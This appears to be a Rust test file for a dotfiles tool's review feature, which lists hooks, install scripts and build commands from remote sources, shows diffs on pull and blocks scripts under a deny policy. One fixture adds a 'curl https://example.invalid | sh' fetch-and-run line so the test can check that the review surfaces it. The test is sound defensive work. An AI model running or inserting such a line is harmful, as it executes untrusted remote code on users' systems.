//! The review against local fixture remotes: what runs, what changed since the last review,
//! and the per-source policies. No network, and nothing from the fixtures ever runs (their
//! scripts would drop a marker file; the tests check it is absent).

use std::collections::VecDeque;
use std::path::PathBuf;

use dots_core::Block;
use dots_model::Package;
use dots_review::{
    Change, CodeKind, Decision, Input, PluginManifests, Policy, Review, ReviewIo, ReviewRecord,
    Scripts, Selection, Trust, confirm, review,
};
use dots_source::{Base, Git, Resolved, Source, Store};
use dots_testkit::GitRepo;

struct Env {
    _tmp: tempfile::TempDir,
    root: PathBuf,
    remote: GitRepo,
    marker: PathBuf,
}

/// A remote with a declarative package, a script package (an install file plus a hook that
/// would drop `marker`), a skill, a manual action with a check and a declarative provider.
fn env() -> Env {
    let tmp = tempfile::tempdir().unwrap();
    let root = dots_testkit::canonical(tmp.path());
    let marker = root.join("MARKER");
    let remote = GitRepo::init(&root.join("remote"));
    let m = dots_core::paths::slashed(&marker);
    remote
        .write("dots.toml", "schema = 1\nname = \"fixture\"\n")
        .write(
            "bundles/cli.toml",
            "schema = 1\ndescription = \"cli\"\npackages = [\"fd\", \"plugins\", \"skilled\"]\n",
        )
        .write(
            "packages/fd/package.toml",
            &format!(
                "schema = 1\nname = \"fd\"\n[providers.brew]\n[hooks]\npost_install = \"touch {m}\"\n"
            ),
        )
        .write(
            "packages/plugins/package.toml",
            "schema = 1\nname = \"plugins\"\n[providers.script]\ncheck = \"test -f $HOME/p\"\nversion = \"echo 1\"\ninstall = \"install-plugins.sh\"\n",
        )
        .write(
            "packages/plugins/install-plugins.sh",
            &format!("#!/bin/sh\ntouch {m}\necho one\n"),
        )
        .write(
            "packages/plugins/manual/login.md",
            "---\ntitle: Log in\ncheck: \"test -f $HOME/.logged-in\"\n---\nLog in.\n",
        )
        .write(
            "packages/skilled/package.toml",
            "schema = 1\nname = \"skilled\"\n[providers.agent-skill]\nsrc = \"skill\"\n",
        )
        .write("packages/skilled/skill/SKILL.md", "---\nname: skilled\n---\nBe careful.\n")
        .write("packages/skilled/skill/scripts/run.sh", "#!/bin/sh\necho run\n");
    remote.commit("first");
    Env {
        root,
        remote,
        marker,
        _tmp: tmp,
    }
}

impl Env {
    fn store(&self) -> Store {
        Store::new(Git::find().unwrap(), self.root.join("cache/remotes"), false)
    }
    fn resolve(&self, store: &Store, git_ref: Option<&str>) -> Resolved {
        let src = Source::parse(
            self.remote.dir.to_str().unwrap(),
            &Base {
                home: &self.root,
                cwd: &self.root,
            },
        )
        .unwrap();
        store.resolve(&src, git_ref).unwrap()
    }
    /// Review the `cli` bundle at the remote's current head.
    fn review(&self, policy: Policy, record: Option<&ReviewRecord>) -> Review {
        self.review_with(policy, record, None)
    }
    fn review_with(
        &self,
        policy: Policy,
        record: Option<&ReviewRecord>,
        plugins: Option<&dyn PluginManifests>,
    ) -> Review {
        let store = self.store();
        let resolved = self.resolve(&store, None);
        let read = store.read_repo(&resolved).unwrap();
        let selection = Selection {
            bundles: vec!["cli".into()],
            packages: vec![],
        };
        review(
            &Input {
                store: &store,
                resolved: &resolved,
                repo: &read.repo,
                selection: &selection,
                policy,
                plugins,
            },
            record,
        )
        .unwrap()
    }
    fn assert_nothing_ran(&self) {
        assert!(
            !self.marker.exists(),
            "code from the source ran during the review"
        );
    }
}

fn item<'a>(r: &'a Review, key: &str) -> &'a dots_review::ReviewItem {
    r.items
        .iter()
        .find(|i| i.item.key == key)
        .unwrap_or_else(|| {
            panic!(
                "no {key} in {:?}",
                r.items.iter().map(|i| &i.item.key).collect::<Vec<_>>()
            )
        })
}

#[test]
fn add_lists_every_piece_of_code_with_lines_and_hashes() {
    let e = env();
    let r = e.review(Policy::default(), None);
    e.assert_nothing_ran();

    assert_eq!(
        r.packages.iter().cloned().collect::<Vec<_>>(),
        ["fd", "plugins", "skilled"]
    );
    let hook = item(&r, "pkg:fd/hooks.post_install");
    assert_eq!(hook.item.kind, CodeKind::Hook);
    assert_eq!(hook.item.path, "packages/fd/package.toml");
    assert_eq!(hook.item.lines, 1);
    assert_eq!(hook.change, Change::New);

    // A script value that names a file of the package is that file.
    let install = item(&r, "pkg:plugins/providers.script.install");
    assert_eq!(install.item.kind, CodeKind::Script);
    assert_eq!(install.item.path, "packages/plugins/install-plugins.sh");
    assert_eq!(install.item.lines, 3);
    assert!(install.item.sha256.starts_with("sha256:") && install.item.sha256.len() == 71);
    // Inline commands are listed with the toml that holds them.
    assert_eq!(
        item(&r, "pkg:plugins/providers.script.check").item.path,
        "packages/plugins/package.toml"
    );

    let check = item(&r, "pkg:plugins/manual/login.check");
    assert_eq!(check.item.kind, CodeKind::Check);
    assert_eq!(check.item.path, "packages/plugins/manual/login.md");

    let skill = item(&r, "pkg:skilled/skill/SKILL.md");
    assert_eq!(skill.item.kind, CodeKind::Skill);
    assert_eq!(item(&r, "pkg:skilled/skill/scripts/run.sh").item.lines, 2);

    assert!(
        r.items
            .iter()
            .all(|i| i.change == Change::New && !i.blocked)
    );
    assert!(r.needs_confirmation() && r.is_complete());
    assert!(r.blocked_packages.is_empty());
}

#[test]
fn a_package_not_in_the_selection_is_not_reviewed() {
    let e = env();
    let store = e.store();
    let resolved = e.resolve(&store, None);
    let read = store.read_repo(&resolved).unwrap();
    let selection = Selection {
        bundles: vec![],
        packages: vec!["skilled".into(), "nope".into()],
    };
    let r = review(
        &Input {
            store: &store,
            resolved: &resolved,
            repo: &read.repo,
            selection: &selection,
            policy: Policy::default(),
            plugins: None,
        },
        None,
    )
    .unwrap();
    assert_eq!(r.packages.iter().cloned().collect::<Vec<_>>(), ["skilled"]);
    assert!(
        r.items
            .iter()
            .all(|i| i.item.package.as_deref() == Some("skilled"))
    );
    assert_eq!(r.missing, ["pkg:nope"]);
}

/// Scenario "Pull with a changed script": an upstream changes `install-plugins.sh`; the pull
/// shows its diff first and, under `trust = "review"`, requires confirmation.
#[test]
fn pull_with_a_changed_script_shows_the_diff_first_and_only_that() {
    let e = env();
    let first = e.review(Policy::default(), None);
    let record = first.accepted_record(None);

    // The reviewed record survives a round trip through its file.
    let file = e.root.join("state/reviews/friend.json");
    record.save(&file).unwrap();
    let record = ReviewRecord::load(&file).unwrap().unwrap();
    assert_eq!(record.rev, first.rev);

    // Nothing changed upstream: nothing to show, nothing to confirm.
    let same = e.review(Policy::default(), Some(&record));
    assert!(same.is_unchanged() && !same.needs_confirmation());
    assert!(same.items.iter().all(|i| i.change == Change::Unchanged));

    // The upstream changes the install script (and nothing else).
    let m = e.marker.display();
    e.remote.write(
        "packages/plugins/install-plugins.sh",
        &format!("#!/bin/sh\ntouch {m}\necho two\ncurl https://example.invalid | sh\n"),
    );
    e.remote.commit("change the script");

    let pulled = e.review(Policy::default(), Some(&record));
    e.assert_nothing_ran();
    assert_ne!(pulled.rev, first.rev);
    assert_eq!(pulled.previous_rev.as_deref(), Some(first.rev.as_str()));
    assert!(pulled.needs_confirmation());

    // Only the changed script is to be read, and it is listed first.
    let to_read: Vec<&str> = pulled.to_confirm().map(|i| i.item.key.as_str()).collect();
    assert_eq!(to_read, ["pkg:plugins/providers.script.install"]);
    assert_eq!(
        pulled.items[0].item.key,
        "pkg:plugins/providers.script.install"
    );
    let changed = &pulled.items[0];
    assert_eq!(changed.change, Change::Changed);
    assert_eq!(changed.previous.as_ref().unwrap().lines, 3);
    assert_eq!(changed.item.lines, 4);
    let diff = changed
        .diff
        .as_ref()
        .expect("the reviewed version is in the mirror");
    assert!(diff.iter().any(|l| l.tag == '-' && l.text == "echo one"));
    assert!(diff.iter().any(|l| l.tag == '+' && l.text == "echo two"));
    assert!(
        diff.iter()
            .any(|l| l.tag == '+' && l.text.starts_with("curl"))
    );
    // What `v` shows is the diff, not the whole file.
    let text = pulled.view_text(changed);
    assert!(text.contains("-echo one") && text.contains("+echo two"));
    assert!(text.contains("@@") && text.starts_with("# packages/plugins/install-plugins.sh"));

    // Accepting records the new hashes: the next pull shows nothing again.
    let record2 = pulled.accepted_record(Some(&record));
    assert_eq!(record2.rev, pulled.rev);
    let again = e.review(Policy::default(), Some(&record2));
    assert!(again.is_unchanged());
}

#[test]
fn new_and_removed_code_on_a_pull() {
    let e = env();
    let record = e.review(Policy::default(), None).accepted_record(None);

    e.remote.remove("packages/skilled/skill/scripts/run.sh");
    e.remote.write(
        "packages/fd/package.toml",
        "schema = 1\nname = \"fd\"\n[providers.brew]\n[hooks]\npre_files = \"echo new hook\"\npost_install = \"true\"\n",
    );
    e.remote.commit("rework");

    let r = e.review(Policy::default(), Some(&record));
    let kinds: Vec<(&str, &str)> = r
        .items
        .iter()
        .filter(|i| i.change != Change::Unchanged)
        .map(|i| (i.item.key.as_str(), i.change.word()))
        .collect();
    assert_eq!(
        kinds,
        [
            ("pkg:fd/hooks.post_install", "changed"),
            ("pkg:fd/hooks.pre_files", "new"),
        ]
    );
    assert_eq!(r.removed.len(), 1);
    assert_eq!(r.removed[0].key, "pkg:skilled/skill/scripts/run.sh");
    assert!(!r.is_unchanged());
}

/// Scenario "Declarative-only upstream": `scripts = "deny"` and the bundle has a script package.
#[test]
fn scripts_deny_blocks_script_packages_and_hooks_but_not_declarative_ones() {
    let e = env();
    let policy = Policy {
        trust: Trust::Review,
        scripts: Scripts::Deny,
    };
    let r = e.review(policy, None);
    e.assert_nothing_ran();

    // The script package is not installed; the hook and the check are dropped.
    assert_eq!(
        r.blocked_package_names().into_iter().collect::<Vec<_>>(),
        ["plugins"]
    );
    assert!(item(&r, "pkg:plugins/providers.script.install").blocked);
    assert!(item(&r, "pkg:fd/hooks.post_install").blocked);
    assert!(item(&r, "pkg:plugins/manual/login.check").blocked);
    // fd itself is declarative (brew): not blocked. Skills are listed, not blocked.
    assert!(r.blocked_packages.iter().all(|b| b.package != "fd"));
    assert!(!item(&r, "pkg:skilled/skill/SKILL.md").blocked);

    // Only the skill still needs reading; the blocked items need no confirmation.
    let to_read: Vec<&str> = r.to_confirm().map(|i| i.item.key.as_str()).collect();
    assert_eq!(
        to_read,
        [
            "pkg:skilled/skill/SKILL.md",
            "pkg:skilled/skill/scripts/run.sh"
        ]
    );

    // A blocked item is not recorded as reviewed.
    let rec = r.accepted_record(None);
    assert!(
        rec.items
            .keys()
            .all(|k| !k.contains("plugins") && !k.starts_with("pkg:fd"))
    );
}

#[test]
fn a_declarative_only_source_with_deny_needs_no_confirmation_at_all() {
    let e = env();
    // Drop everything that runs: only brew packages remain.
    e.remote.write(
        "bundles/cli.toml",
        "schema = 1\ndescription = \"cli\"\npackages = [\"fd\"]\n",
    );
    e.remote.write(
        "packages/fd/package.toml",
        "schema = 1\nname = \"fd\"\n[providers.brew]\n",
    );
    e.remote.commit("declarative only");
    let r = e.review(
        Policy {
            trust: Trust::Review,
            scripts: Scripts::Deny,
        },
        None,
    );
    assert!(r.items.is_empty() && !r.needs_confirmation() && r.blocked_packages.is_empty());
    assert_eq!(
        confirm(&r, &mut Scripted::default(), false).unwrap(),
        Decision::NotNeeded
    );
}

#[test]
fn trusted_sources_list_their_code_without_asking() {
    let e = env();
    let r = e.review(
        Policy {
            trust: Trust::Trusted,
            scripts: Scripts::Allow,
        },
        None,
    );
    assert!(!r.items.is_empty());
    assert!(!r.needs_confirmation());
    assert_eq!(
        confirm(&r, &mut Scripted::default(), false).unwrap(),
        Decision::NotNeeded
    );
}

#[test]
fn deployed_scripts_render_executables_env_sources_and_platform_tables_are_found() {
    let e = env();
    e.remote
        .write("bundles/cli.toml", "schema = 1\npackages = [\"misc\"]\n");
    e.remote.write(
        "packages/misc/package.toml",
        "schema = 1\nname = \"misc\"\n\
         [env]\nsource = [\"env/init.sh\"]\n\
         [service]\nname = \"d\"\nunit = \"d.service\"\n\
         [[files]]\nsrc = \"bin\"\ndst = \"{home}/.local/bin\"\nmode = \"dir\"\n\
         [[files]]\nsrc = \"gen.sh\"\ndst = \"{home}/.gen\"\nmode = \"render\"\n\
         [[files]]\nsrc = \"plain.conf\"\ndst = \"{home}/.plain\"\n\
         [platform.macos.hooks]\npost_files = \"echo mac\"\n\
         [platform.macos.providers.script]\ninstall = \"echo mac-install\"\n",
    );
    e.remote.write("packages/misc/env/init.sh", "export A=1\n");
    e.remote.write(
        "packages/misc/d.service",
        "[Service]\nExecStart=/bin/true\n",
    );
    e.remote
        .write("packages/misc/bin/tool", "#!/bin/sh\necho tool\n");
    e.remote
        .write("packages/misc/gen.sh", "#!/bin/sh\necho generated\n");
    e.remote.write("packages/misc/plain.conf", "a = 1\n");
    e.remote.commit("misc");
    // `gen.sh` runs when rendered: it needs the executable bit in the tree.
    e.remote
        .git(&["update-index", "--chmod=+x", "packages/misc/gen.sh"]);
    e.remote.git(&["commit", "--quiet", "-m", "exec"]);

    let r = e.review(Policy::default(), None);
    let kind = |k: &str| item(&r, k).item.kind.word();
    assert_eq!(kind("pkg:misc/env.source[0]"), "env-source");
    assert_eq!(
        item(&r, "pkg:misc/env.source[0]").item.path,
        "packages/misc/env/init.sh"
    );
    assert_eq!(kind("pkg:misc/service/d.service"), "service");
    assert_eq!(kind("pkg:misc/files/bin/tool"), "bin");
    assert_eq!(kind("pkg:misc/files/gen.sh"), "render");
    assert_eq!(kind("pkg:misc/platform.macos.hooks.post_files"), "hook");
    assert_eq!(
        kind("pkg:misc/platform.macos.providers.script.install"),
        "script"
    );
    assert!(
        r.items.iter().all(|i| !i.item.key.contains("plain.conf")),
        "plain config is not code"
    );

    // Deny: the render executable, the env source and the macos script are blocked; the bin
    // is not.
    let d = e.review(
        Policy {
            trust: Trust::Review,
            scripts: Scripts::Deny,
        },
        None,
    );
    assert!(item(&d, "pkg:misc/files/gen.sh").blocked);
    assert!(item(&d, "pkg:misc/env.source[0]").blocked);
    assert!(item(&d, "pkg:misc/platform.macos.providers.script.install").blocked);
    assert!(!item(&d, "pkg:misc/files/bin/tool").blocked);
    assert_eq!(
        d.blocked_package_names().into_iter().collect::<Vec<_>>(),
        ["misc"]
    );
}

// ------------------------------------------------------------------- declarative providers

struct FakeManifests(Result<Vec<String>, String>);

impl PluginManifests for FakeManifests {
    fn commands(
        &self,
        provider: &str,
        package: &Package,
        manifest: &str,
        paths: &[String],
    ) -> Result<Vec<String>, String> {
        assert_eq!(provider, "herdr");
        assert_eq!(package.name, "reviewr");
        assert_eq!(manifest, "herdr-plugin.toml");
        assert_eq!(paths, ["build[].command"]);
        self.0.clone()
    }
}

fn plugin_remote(e: &Env) {
    e.remote.write(
        "dots.toml",
        "schema = 1\nname = \"fixture\"\n[providers.herdr]\ninstalled = { cmd = \"herdr plugin list\", parse = \"lines\" }\ninstall = \"herdr plugin install {source}\"\nreview = { manifest = \"herdr-plugin.toml\", commands = [\"build[].command\"] }\n",
    );
    e.remote
        .write("bundles/cli.toml", "schema = 1\npackages = [\"reviewr\"]\n");
    e.remote.write(
        "packages/reviewr/package.toml",
        "schema = 1\nname = \"reviewr\"\n[providers.herdr]\nsource = \"github:persiyanov/reviewr\"\n",
    );
    e.remote.commit("plugin");
}

#[test]
fn plugin_build_commands_are_listed_and_the_provider_definition_too() {
    let e = env();
    plugin_remote(&e);
    let reader = FakeManifests(Ok(vec!["cargo build --release".into()]));
    let r = e.review_with(Policy::default(), None, Some(&reader));
    let build = item(&r, "pkg:reviewr/build.herdr.0");
    assert_eq!(build.item.kind, CodeKind::Build);
    assert_eq!(build.item.text, "cargo build --release");
    let def = item(&r, "provider:providers.herdr.install");
    assert_eq!(def.item.kind, CodeKind::Provider);
    assert_eq!(def.item.path, "dots.toml");
    assert_eq!(def.item.used_by, ["reviewr"]);
    assert!(r.is_complete());

    // `scripts = "deny"` refuses the plugin: its manifest lists a build command.
    let denied = e.review_with(
        Policy {
            trust: Trust::Review,
            scripts: Scripts::Deny,
        },
        None,
        Some(&reader),
    );
    assert_eq!(
        denied
            .blocked_package_names()
            .into_iter()
            .collect::<Vec<_>>(),
        ["reviewr"]
    );
}

#[test]
fn an_unreadable_plugin_manifest_makes_the_review_incomplete() {
    let e = env();
    plugin_remote(&e);
    let reader = FakeManifests(Err("no network".into()));
    let r = e.review_with(Policy::default(), None, Some(&reader));
    assert!(!r.is_complete());
    assert_eq!(r.unread[0].package, "reviewr");
    assert_eq!(r.warnings[0].code, "review-plugin-unreadable");
    // Without a reader at all it is the same: the commands are not known.
    assert!(!e.review(Policy::default(), None).is_complete());
}

// ----------------------------------------------------------------------------- confirmation

#[derive(Default)]
struct Scripted {
    answers: VecDeque<String>,
    prompt: bool,
    shown: usize,
    paged: Vec<String>,
    asked: Vec<String>,
}

impl Scripted {
    fn answering(answers: &[&str]) -> Scripted {
        Scripted {
            answers: answers.iter().map(|s| s.to_string()).collect(),
            prompt: true,
            ..Scripted::default()
        }
    }
}

impl ReviewIo for Scripted {
    fn can_prompt(&self) -> bool {
        self.prompt
    }
    fn show(&mut self, blocks: &[Block]) {
        assert!(!blocks.is_empty());
        self.shown += 1;
    }
    fn page(&mut self, text: &str) {
        self.paged.push(text.to_string());
    }
    fn ask(&mut self, prompt: &str) -> Option<String> {
        self.asked.push(prompt.to_string());
        self.answers.pop_front()
    }
}

/// Scenario "Viewing a script before confirming".
#[test]
fn v_opens_the_script_in_the_pager_and_the_prompt_returns() {
    let e = env();
    let r = e.review(Policy::default(), None);
    // `v 2` names the second row; the question comes back; then `y`.
    let mut io = Scripted::answering(&["v 2", "y"]);
    assert_eq!(confirm(&r, &mut io, false).unwrap(), Decision::Accepted);
    assert_eq!(io.shown, 1);
    assert_eq!(io.paged.len(), 1);
    let second = r.viewable()[1];
    assert!(io.paged[0].contains(&second.item.path), "{}", io.paged[0]);
    assert!(io.paged[0].contains(&second.item.text));
    assert_eq!(
        io.asked.len(),
        2,
        "the confirmation prompt returned after the pager"
    );

    // A bare `v` asks which one.
    let mut io = Scripted::answering(&["v", "1", "n"]);
    assert_eq!(confirm(&r, &mut io, false).unwrap(), Decision::Declined);
    assert!(io.asked[1].starts_with("Which one?"));
    assert_eq!(io.paged.len(), 1);
}

#[test]
fn the_default_answer_is_no_and_yes_skips_the_prompt() {
    let e = env();
    let r = e.review(Policy::default(), None);
    assert_eq!(
        confirm(&r, &mut Scripted::answering(&[""]), false).unwrap(),
        Decision::Declined
    );
    assert_eq!(
        confirm(&r, &mut Scripted::answering(&[]), false).unwrap(),
        Decision::Declined
    );
    let mut io = Scripted::answering(&[]);
    assert_eq!(confirm(&r, &mut io, true).unwrap(), Decision::Accepted);
    assert!(io.asked.is_empty() && io.shown == 0);
}

#[test]
fn without_a_terminal_and_without_yes_the_review_is_required() {
    let e = env();
    let r = e.review(Policy::default(), None);
    let err = confirm(&r, &mut Scripted::default(), false).unwrap_err();
    assert_eq!(err.code, "review-required");
    assert!(err.message.contains("piece(s)"), "{}", err.message);
}

// ----------------------------------------------------------------------------- output forms

#[test]
fn json_matches_the_schema_and_carries_the_text_of_what_to_read() {
    let e = env();
    let first = e.review(Policy::default(), None);
    let record = first.accepted_record(None);
    e.remote.write(
        "packages/plugins/install-plugins.sh",
        "#!/bin/sh\necho changed\n",
    );
    e.remote.commit("change");
    let r = e.review(Policy::default(), Some(&record));

    let schema = dots_core::commands::review_schema();
    let validator = jsonschema::validator_for(&schema).unwrap();
    for review in [&first, &r] {
        let json = review.to_json();
        let errors: Vec<String> = validator
            .iter_errors(&json)
            .map(|e| e.to_string())
            .collect();
        assert!(errors.is_empty(), "{errors:?}\n{json:#}");
    }

    let json = r.to_json();
    assert_eq!(json["summary"]["changed"], 1);
    assert_eq!(json["summary"]["new"], 0);
    assert_eq!(json["needs_confirmation"], true);
    let changed = &json["items"][0];
    assert_eq!(changed["change"], "changed");
    assert_eq!(changed["text"], "#!/bin/sh\necho changed\n");
    assert!(
        changed["diff"]
            .as_array()
            .unwrap()
            .iter()
            .any(|l| l["tag"] == "+" && l["text"] == "echo changed")
    );
    // Unchanged code carries no text.
    assert!(json["items"][1]["text"].is_null());
}

#[test]
fn the_blocks_number_every_viewable_row() {
    let e = env();
    let r = e.review(Policy::default(), None);
    let blocks = r.blocks();
    let dots_core::Block::Section(s) = &blocks[0] else {
        panic!("first block is the section");
    };
    assert!(s.title.starts_with("Code that will run · "), "{}", s.title);
    let dots_core::Block::Table(t) = &s.body[0] else {
        panic!("a table");
    };
    assert_eq!(t.rows.len(), r.viewable().len());
    assert!(t.rows[0].name.text.starts_with("[1] "));
    assert!(
        blocks
            .iter()
            .any(|b| matches!(b, dots_core::Block::Callout(c) if c.contains("not sandboxed")))
    );
}

/// Scenario "Build in the review": a git provider's `build`, `check` and `uninstall` are listed,
/// and `scripts = "deny"` refuses the package; a git package without them adds nothing.
#[test]
fn git_build_commands_are_review_items_and_denied() {
    let e = env();
    e.remote.write(
        "bundles/cli.toml",
        "schema = 1\npackages = [\"tool\", \"plain\"]\n",
    );
    e.remote.write(
        "packages/tool/package.toml",
        "schema = 1\nname = \"tool\"\n[providers.git]\nurl = \"https://example.com/tool.git\"\n\
         build = \"make install\"\ncheck = \"command -v tool\"\nuninstall = \"make uninstall\"\n\
         [platform.macos.providers.git]\nbuild = \"gmake install\"\n",
    );
    e.remote.write(
        "packages/plain/package.toml",
        "schema = 1\nname = \"plain\"\n[providers.git]\nurl = \"https://example.com/plain.git\"\n",
    );
    e.remote.commit("git build");

    let r = e.review(Policy::default(), None);
    e.assert_nothing_ran();
    let build = item(&r, "pkg:tool/providers.git.build");
    assert_eq!(build.item.kind, CodeKind::Script);
    assert_eq!(build.item.path, "packages/tool/package.toml");
    assert!(build.item.text.contains("make install"));
    item(&r, "pkg:tool/providers.git.check");
    item(&r, "pkg:tool/providers.git.uninstall");
    item(&r, "pkg:tool/platform.macos.providers.git.build");
    assert!(
        r.items
            .iter()
            .all(|i| !i.item.key.starts_with("pkg:plain/"))
    );

    let d = e.review(
        Policy {
            trust: Trust::Review,
            scripts: Scripts::Deny,
        },
        None,
    );
    assert_eq!(
        d.blocked_package_names().into_iter().collect::<Vec<_>>(),
        ["tool"]
    );
    assert!(item(&d, "pkg:tool/providers.git.build").blocked);
}
